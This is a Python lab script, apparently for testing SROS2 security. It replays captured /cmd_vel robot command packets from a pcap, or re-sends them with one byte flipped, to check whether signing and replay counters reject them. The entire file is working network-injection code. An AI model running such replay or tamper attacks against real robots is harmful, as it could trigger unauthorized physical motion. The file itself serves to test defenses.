#!/usr/bin/env python3
"""Replay / tamper attacker for the SROS2 lab. Runs in the `other` namespace as root.

It reads a pcap of REAL encrypted /cmd_vel packets (captured while the operator was
sending) and re-sends them to the robot, to answer two questions:
  replay  - does resending the exact recorded bytes make the robot act again?
  tamper  - does changing one byte of a recorded packet get it past the robot?

SROS2 should refuse both: every secured RTPS message is signed (so a changed byte
breaks the signature) and the signature covers a counter (so an exact copy is stale).
This tool never has the session keys; it only copies bytes off the wire, like any
eavesdropper on the same network.

Usage:  python3 replay_attack.py <pcap> replay|tamper [count]
"""
import sys
from scapy.all import rdpcap, sendp, Ether, IP, UDP, Raw

OPERATOR_IP = "10.98.0.2"
IFACE = "eth0"


def cmd_packets(pcap):
    """The UDP packets the operator sent, in capture order (keep whatever
    destination they had: DDS data is unicast to the robot, discovery is multicast)."""
    out = []
    for pkt in rdpcap(pcap):
        if UDP in pkt and IP in pkt and pkt[IP].src == OPERATOR_IP and Raw in pkt:
            out.append(pkt)
    return out


def flip_one_byte(pkt):
    """Return a copy with one payload byte changed and the checksums recomputed,
    so the kernel still delivers it and only the DDS signature check can reject it."""
    raw = bytearray(bytes(pkt[Raw].load))
    raw[len(raw) // 2] ^= 0x01            # flip the lowest bit of a middle byte
    new = Ether(src=pkt[Ether].src, dst=pkt[Ether].dst) / \
        IP(src=pkt[IP].src, dst=pkt[IP].dst) / \
        UDP(sport=pkt[UDP].sport, dport=pkt[UDP].dport) / bytes(raw)
    return new                            # scapy recomputes IP/UDP checksums on send


def main():
    if len(sys.argv) < 3:
        print(__doc__)
        return 2
    pcap, mode = sys.argv[1], sys.argv[2]
    count = int(sys.argv[3]) if len(sys.argv) > 3 else 20

    all_pkts = rdpcap(pcap)
    packets = cmd_packets(pcap)
    if not packets:
        print(f"no packets from the operator ({OPERATOR_IP}) found in {pcap} - nothing to replay.")
        from collections import Counter
        srcs = Counter(p[IP].dst if IP in p else "non-ip" for p in all_pkts)
        print(f"the capture holds {len(all_pkts)} packet(s); destinations seen: {dict(srcs)}")
        print("if you see only a multicast address (239.x) the data went over shared memory, not the wire.")
        return 1
    print(f"{len(packets)} recorded command packet(s) in the capture")

    sample = packets[0]
    frames = [sample] * count if mode == "replay" else [flip_one_byte(sample) for _ in range(count)]
    sendp(frames, iface=IFACE, verbose=False)
    print(f"{mode}: sent {count} packet(s) to the robot. Now check the robot's log.")
    return 0


if __name__ == "__main__":
    sys.exit(main())
